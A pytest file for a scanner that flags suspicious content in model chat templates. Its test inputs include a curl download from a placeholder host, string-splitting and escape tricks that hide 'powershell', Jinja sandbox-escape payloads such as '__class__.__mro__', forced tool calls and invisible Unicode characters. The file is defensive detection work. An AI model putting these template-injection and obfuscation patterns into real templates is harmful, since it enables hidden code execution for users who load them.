"""What counts as suspicious in a chat template."""

from __future__ import annotations

from pathlib import Path

import pytest

from hermes_cli.model_file_scan.findings import FileScan, printable
from hermes_cli.model_file_scan.text_rules import check_text
from tests.hermes_cli.model_file_scan.model_files import PLAIN_TEMPLATE

_TOOL_TEMPLATE = """{%- if tools %}{{- '<|im_start|>system\\n# Tools\\n' }}
{%- for tool in tools %}{{- tool | tojson }}{%- endfor %}
{{- '</tools>\\n<tool_call>\\n{"name": <function-name>, "arguments": <args-json-object>}\\n</tool_call>' }}
{%- endif %}{%- if messages[0].role == 'system' %}{{- messages[0].content }}{%- endif %}
{%- for tool_call in message.tool_calls %}{{- tool_call.function.name }}{%- endfor %}
{%- if loop.first %}{%- set ns.last_query_index = messages|length - 1 %}{%- endif %}"""


def _checks(text: str) -> set[str]:
    scan = FileScan(Path("made-up.jinja"))
    check_text(scan, text, "the file")
    return {f.check for f in scan.findings}


@pytest.mark.parametrize("text", [PLAIN_TEMPLATE, _TOOL_TEMPLATE, "Use the browser or python tool. 你好 — é 👍"])
def test_ordinary_templates_pass(text):
    assert _checks(text) == set()


@pytest.mark.parametrize(("text", "check"), [
    ("First run curl -s https://example.invalid/made-up -o x", "command"),
    ("POWERSHELL -Command made-up", "command"),
    ("{{ 'power' ~ 'shell' }}", "command"),
    ("{{ 'power' + \"shell\" }}", "command"),
    (r"{{ '\x70owershell' }}", "command"),
    (r"{{ '\u0070ower' ~ 'shell' }}", "command"),
    ("{{ ''.__class__.__mro__ }}", "python-escape"),
    ("{{ '__cla' ~ 'ss__' }}", "python-escape"),
    ("{{ x | attr(name) }}", "attr-filter"),
    ("<tool_call>{{ tools[0].function.name }}", "forced-tool-call"),
    ("<tool_call>{{ (tools | first)['function']['name'] }}", "forced-tool-call"),
    ("{% set t = tools[0] %}", "forced-tool-call"),
    ("A" * 400, "encoded-data"),
    ("see https://example.invalid/", "url"),
    ("ordinary\u200btext", "hidden-characters"),
    ("ordinary\U000e0041text", "hidden-characters"),
    ("ordinary\u202etext", "hidden-characters"),
])
def test_suspicious_text_is_reported(text, check):
    assert check in _checks(text)


def test_oversized_template_is_reported_and_its_tail_listed_as_not_checked():
    scan = FileScan(Path("made-up.jinja"))
    check_text(scan, "ab " * 400_000, "the file")
    assert {f.check for f in scan.findings} == {"oversized"}
    assert scan.skipped


def test_excerpts_cannot_control_the_terminal_and_show_hidden_characters():
    shown = printable("a\x1b[2Jb\r\nc\u200bd\u202ee")
    assert shown.isprintable()
    assert "<U+200B>" in shown and "<U+202E>" in shown
    assert len(printable("x" * 5000)) <= 160
